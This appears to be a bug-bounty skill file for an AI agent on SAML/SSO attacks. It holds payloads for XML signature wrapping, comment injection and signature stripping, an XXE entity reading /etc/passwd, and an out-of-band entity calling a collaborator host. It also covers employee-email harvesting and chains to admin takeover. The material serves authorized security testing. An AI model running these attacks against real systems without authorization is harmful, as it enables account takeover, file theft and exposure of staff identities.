---
name: hunt-saml
description: "OWNS the SAML assertion layer — XML Signature Wrapping (XSW1-8), comment injection, signature stripping, key confusion, audience/replay, XXE-in-assertion. Cedes broader cross-protocol auth bypass → hunt-auth-bypass, SAML-fronted OAuth tokens → hunt-oauth, takeover chaining → hunt-ato. Triggers: any /saml, /Shibboleth.sso, /sso/saml/, ADFS endpoint, or a reachable AssertionConsumerService."
sources: cve_database, oasis_saml_spec, academic_research, public_research, sam_curry
report_count: 8
---

## 20. SAML / SSO ATTACKS
> SSO bugs frequently pay High–Critical. XML parsers are notoriously inconsistent.

### Attack Surface
```bash
# Find SAML endpoints
cat recon/$TARGET/urls.txt | grep -iE "saml|sso|login.*redirect|oauth|idp|sp"
# Key endpoints: /saml/acs (assertion consumer service), /sso/saml, /auth/saml/callback
```

### Attack 1: XML Signature Wrapping (XSW)
```xml
<!-- BEFORE: valid assertion by user@company.com -->
<saml:Response>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid, covers ID=legit --></ds:Signature>
  </saml:Assertion>
</saml:Response>

<!-- AFTER: inject evil assertion. Signature still validates (covers #legit).
     App processes the FIRST assertion found = evil. -->
<saml:Response>
  <saml:Assertion ID="evil">
    <NameID>admin@company.com</NameID>  <!-- Attacker-controlled -->
  </saml:Assertion>
  <saml:Assertion ID="legit">
    <NameID>user@company.com</NameID>
    <ds:Signature><!-- Valid --></ds:Signature>
  </saml:Assertion>
</saml:Response>
```
**Caveat — this works only when both hold:** (1) the signature's `<Reference URI="#legit">` still resolves to the signed element after you move it, and (2) the SP's assertion-selection logic reads a DIFFERENT element than the signature validator checked. The naive "evil assertion with no signature" shown above is rejected by many hardened validators that require the signed element to be the processed one — do NOT conclude "not vulnerable" from that single shape. Walk all eight placements (signed element as child/sibling/wrapper of the evil one, Response-level vs Assertion-level signature): see the **XSW1-XSW8 catalog** in `security-arsenal` and test each with SAMLRaider's XSW presets.

### Attack 2: Comment Injection in NameID
```xml
<!-- Attacker registers/controls account: admin@company.com.evil.com -->
<NameID>admin@company.com<!---->.evil.com</NameID>
<!-- Signed canonical form (C14N without-comments strips the comment BEFORE
     digest): "admin@company.com.evil.com" — the value the signature covers. -->
<!-- App's XML processor also strips the comment but only reads the text node
     UP TO the comment boundary: "admin@company.com" — a DIFFERENT effective
     identity than was signed. The discrepancy is the bug. -->
<!-- Works when signer's C14N and app's text extraction disagree on comments.
     CVE-2017-11427 (python-saml / OneLogin), CVE-2017-11428 (ruby-saml / OneLogin). -->
```

### Attack 3: Signature Stripping
```
1. Decode SAMLResponse: echo "BASE64" | base64 -d | xmllint --format - > saml.xml
2. Delete the entire <Signature> element
3. Change NameID to admin@company.com
4. Re-encode: base64 -w0 saml.xml  (POST binding = raw base64, NO compression; Redirect binding uses raw DEFLATE — not gzip)
5. Submit — if server doesn't verify signature presence = admin ATO
```

### Attack 4: XXE in SAML Assertion
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<saml:Assertion>
  <NameID>&xxe;</NameID>
</saml:Assertion>
```
**Oracle (never conclude from a silent 200):**
- **Error-reflection (in-band):** if the SP echoes NameID into an error page, audit log, or user-profile field, `file:///etc/passwd` contents surface there — confirmed file read.
- **Blind (OOB):** no reflection → switch to an out-of-band entity and point it at a Burp Collaborator / unique DNS name:
  `<!DOCTYPE foo [<!ENTITY % ext SYSTEM "http://collab.oast/x"> %ext;]>`
  A DNS/HTTP hit at Collaborator = the parser resolved external entities = XXE (exfil the file via a parameter-entity OOB DTD). No hit after both shapes = DOCTYPE/entity processing is disabled; not vulnerable.

### Attack 5: NameID Manipulation
```
Test these NameID values:
- admin@company.com (generic admin)
- administrator@company.com
- support@target.com
- Any email found in disclosed reports for this program
- ${7*7} (SSTI if NameID gets rendered in a template)
```

### Tools
```bash
# SAMLRaider (Burp extension) — automated XSW testing
# BApp Store → SAMLRaider → intercept SAMLResponse → SAML Raider tab

# Manual workflow:
echo "BASE64_SAML" | base64 -d > saml.xml
# Edit saml.xml
base64 -w0 saml.xml  # Re-encode
# URL-encode the result before sending as SAMLResponse parameter
```

### SAML Triage
```
XSW successful   = Critical (ATO any user)
Sig stripping    = Critical (ATO any user)
Comment injection = High (ATO admin)
XXE in assertion = High (file read / SSRF)
NameID manip     = Medium/High (depends on what NameID maps to)
```

### Validation Discipline (run before writing any SAML finding)
- **Prove takeover of a SECOND account.** Use attacker test account A to forge/wrap an assertion asserting the identity of a separate test account B you do not control the session of. The finding is real only when A's forged assertion lands you in an authenticated session as B (or admin) — a modified assertion the SP accepts for *your own* identity, or a theoretical XML change that never crosses an authorization boundary, is Informational, not Critical.
- **Confirm the auth decision actually changed.** After submitting the altered `SAMLResponse`, land on a B-only / admin-only page or API and read B's data back. A 200 on `/saml/acs` alone is not proof — the SP may have re-pinned to your real session.
- **Blind steps need an OOB oracle, not a status code.** XXE and any external-fetch path confirm via Burp Collaborator (see Attack 4); comment-injection confirms by logging in as the discrepant identity, not by the response looking different.
- **False-positive killer:** if the SP ignores your change and keys the session off a server-side value (existing session cookie, re-validated signature over the processed element), there is no finding.

---

## Techniques From Researcher Blogs

XML-layer attacks (above) are only half of SSO. The chains below attack the **IdP↔SP trust fabric** itself — where the assertion is cryptographically fine but the *trust relationship* is misconfigured. These are the ones that actually pay out in enterprise SSO. Distilled from large real-world engagements.

### Attack 6: Shared identity store → low-trust SP mints an identity the high-trust SP accepts
SAML-specific core: multiple SPs federate to one IdP/user store, so a principal provisioned at a weakly-gated SP (public self-registration) yields an assertion every federated SP honors — the trust is in the shared store, not the individual SP. Register at the weak SP, drive its SSO-initiation URL at a privileged SP; if logged in, the store is shared and audience-binding is absent (ties into Attack 10). (Mercedes-Benz public reg on `umas.mercedes-benz.com` → `git.mercedes-benz.com`/Jenkins/XENTRY — https://samcurry.net/web-hackers-vs-the-auto-industry)
> The SP-estate enumeration (which hosts 302 to the IdP, which allow open registration) is generic SSO recon — run it from `hunt-ato` Path 13 (sibling-app pivot); the multi-tenant assertion-reuse mechanics live in Attack 10 below.

### Attack 7: SSO gates the branded UI, not the backend API
Generic across SSO protocols and already carried by **`hunt-oauth` (technique T4)** and `hunt-ato` Path 13 — the SP 302s to the IdP but the SPA bundle + backend routes answer with no validated assertion. SAML-specific note: the assertion is never consumed server-side, so there is no assertion to attack — pull the JS bundle, extract `apiUrl`/`apiKey`/routes, and call the backend directly. Full probe/escalation steps → `hunt-oauth` T4. (Ferrari `cms-dealer.*`)

### Attack 8: Second factor is a client-side modal after the assertion
Not SAML-specific — a client-side 2FA/security-question overlay shown post-assertion while server data loads regardless. Owned by **`hunt-mfa-bypass`** (client-side gate bypass) and `hunt-ato` Path 7; comment out the modal trigger (`//$('#securityQuestionModal').modal('show');`) and confirm backend calls still return data. Test here only to finish a SAML chain; report the 2FA bypass itself via `hunt-mfa-bypass`. (Subaru STARLINK admin)

### Attack 9: Find a valid IdP principal to target (NameID is not guessed, it's harvested)
XSW/signature-stripping need a real `NameID` to impersonate. Harvest, don't guess: LinkedIn + corp email convention (`[first_initial][last]@corp.com`) → validate against an unauthenticated oracle that distinguishes valid vs invalid principals. (Subaru `getSecurityQuestion.json?email=` returns the question for valid emails only; BMW wildcard `GET /rest/api/users/sam*` — https://samcurry.net/hacking-subaru, https://samcurry.net/web-hackers-vs-the-auto-industry)
```bash
# email-validity oracle: valid principal returns a security question / 200; invalid returns error
GET /adminProfile/getSecurityQuestion.json?email=jdoe@corp.com
# wildcard principal query: enumerate without knowing the exact username
GET /rest/api/users/jdoe*
```
Feed the confirmed `NameID`/email straight into Attack 1 (XSW), Attack 3 (sig-strip), or Attack 5 (NameID manip).

### Attack 10: Audience-restriction not validated → cross-tenant / cross-IdP assertion reuse
Reinforces the XSW chain: many SPs never check `<AudienceRestriction>`/`<Audience>`, so an assertion minted for tenant/SP A is accepted by SP B. In federated multi-tenant estates this crosses org boundaries. **Probe:** capture a valid assertion from a low-value tenant, replay it (or XSW it) at a higher-value SP that shares the IdP; if accepted, audience binding is absent. Confirm the SP also ignores `Destination`/`Recipient`.

---

## Related Skills & Chains

- **`hunt-ato`** — SAML XSW with absent audience-restriction validation is the canonical SP-impersonation-of-admin chain. Chain primitive: XSW1 attack relocates signed assertion to a secondary position + injects evil assertion with `NameID=admin@target.com` in primary position + SP processes first assertion (the evil one) + SP doesn't validate `<AudienceRestriction>` so an assertion intended for IdP-A is accepted by SP-B → admin ATO across federated tenant boundary.
- **`hunt-auth-bypass`** — SAML signature-stripping is the textbook auth-bypass pattern; this skill provides the SAML mechanics, hunt-auth-bypass provides the broader bypass-discipline. Chain primitive: capture valid SAMLResponse → regex-strip `<ds:Signature>` element entirely → modify `<NameID>` to admin → re-encode base64 → POST to `/saml/acs` → SP wantAssertionsSigned=false silently accepts → admin session issued without any cryptographic challenge.
- **`hunt-oauth`** — SAML-fronted OAuth issuers turn assertion-level bugs into token-level ATO. Chain primitive: SP issues OAuth bearer tokens after SAML assertion validation + XSW alters NameID to admin → SP's token endpoint issues OAuth token bearing admin claims → all downstream OAuth-scoped APIs (admin API, billing API, user-management API) grant admin access from a single forged assertion.
- **`hunt-xxe`** — SAML assertions ARE XML; XXE in the assertion parser is a separate chain on top of XSW. Chain primitive: SAML parser without `disallow-doctype-decl` + `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` in assertion + `<NameID>&xxe;</NameID>` → SP renders/logs NameID → /etc/passwd contents leak in error response or audit log → file-read primitive on SAML SP infrastructure.
- **`security-arsenal`** — Pull the SAML/XSW Payload Catalog (XSW1-XSW8 templates, comment-injection variants for libxml/Xerces/MSXML parser differences, signature-wrapping with multiple Reference elements, key-confusion payloads where attacker-IdP-signed assertions are accepted by trust-naive SPs) and the always-rejected list for "SAMLResponse accepted on the wrong endpoint" claims that don't actually validate.
- **`triage-validation`** — Run the Pre-Severity Gate before claiming Critical on a SAML "vulnerability" that only modifies non-security-relevant attributes (display name, locale) without altering NameID, AuthnContext, or role-bearing AttributeStatements. Theoretical XML manipulation that doesn't cross an authorization boundary is Informational, not Critical — the auth-decision-changing step is the gate.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### The Fragile Lock: Novel Bypasses For SAML Authentication (2025, PortSwigger)
- **What:** New SAML authentication bypass techniques targeting modern SAML libraries and implementations
- **When to use:** target uses SAML SSO — especially Ruby, Java, or .NET SAML libraries
- **Key insight:** novel signature-wrapping and assertion manipulation techniques that bypass updated SAML libraries' defenses against XSW1-8. Tests parser-specific behaviors in libxml2, Xerces, and MSXML that create new XSW variants.
- URL: https://portswigger.net/research/the-fragile-lock

### SAML Roulette: The Hacker Always Wins (2025, PortSwigger)
- **What:** Probabilistic SAML attacks — even with signature validation, race conditions and parser state make attacks succeed intermittently
- **When to use:** target's SAML validation seems correct on individual tests but may be exploitable over many attempts
- **Key insight:** some SAML implementations have non-deterministic parsing behavior where signature validation and assertion extraction use different parser states — run the attack multiple times; it may succeed 1-in-N attempts, which is enough for exploitation
- URL: https://portswigger.net/research/saml-roulette-the-hacker-always-wins

### Ruby-SAML / GitLab Authentication Bypass — CVE-2024-45409 (2024)
- **What:** Critical auth bypass in ruby-saml library affecting GitLab and all Ruby SAML SPs
- **When to use:** target uses Ruby-based SAML SSO (GitLab, Discourse, any Rails app with OmniAuth SAML)
- **Key insight:** the ruby-saml library's XPath-based signature validation could be tricked by wrapping the signed assertion — attacker crafts a SAMLResponse where the signature validates against the original assertion but the SP extracts the attacker's modified assertion for authentication
- URL: https://projectdiscovery.io/blog/ruby-saml-gitlab-auth-bypass

### GitHub Enterprise SAML Authentication Bypass (2024, ProjectDiscovery)
- **What:** SAML auth bypass on GitHub Enterprise Server via assertion manipulation
- **When to use:** target runs GitHub Enterprise with SAML SSO configured
- **Key insight:** specific to GHES's SAML processing — the assertion consumer service processed manipulated assertions differently from how signature validation evaluated them, enabling admin impersonation
- URL: https://projectdiscovery.io/blog/github-enterprise-saml-authentication-bypass

### Hacking the Cloud with SAML (2022, top-10 #4)
- **What:** Exploiting SAML misconfigurations in cloud environments (AWS, Azure, GCP) for cross-tenant access
- **When to use:** target uses SAML federation for cloud IAM (AWS SSO, Azure AD, GCP Workforce Identity)
- **Key insight:** cloud SAML federations often accept assertions with minimal audience/recipient validation — a forged or replayed assertion from one tenant's IdP may be accepted by another tenant's SP if they share the same cloud IdP infrastructure
- URL: https://www.youtube.com/watch?v=WHn-6xHL7mI

### Duo SAML Vulnerabilities Affecting Multiple Implementations (2018)
- **What:** Signature-wrapping vulnerabilities in multiple SAML libraries discovered by Duo Labs
- **When to use:** target uses any of the affected libraries (OneLogin python-saml, OneLogin ruby-saml, Clever saml2-js, OmniAuth SAML, Shibboleth)
- **Key insight:** comment injection in NameID (`admin@target.com<!---->.evil.com`) causes the XML parser to process a different value than what the signature covers — the signature validates against the full string but the SP extracts only the pre-comment portion
- URL: https://duo.com/blog/duo-finds-saml-vulnerabilities-affecting-multiple-implementations

### Bypassing SAML 2.0 SSO with XML Signature Attacks (2016, Tim Goddard)
- **What:** Practical guide to all XSW (XML Signature Wrapping) attack variants with working payloads
- **When to use:** reference for XSW1-XSW8 payloads when testing any SAML SP
- **Key insight:** systematic methodology for XSW testing — move the signed assertion to different positions in the document tree and check if the SP validates the signature on the original but processes the attacker's injected assertion. Includes XPath confusion between `//Assertion[1]` vs `//Assertion[last()]`
- URL: https://research.aurainfosec.io/pentest/bypassing-saml20-sso/
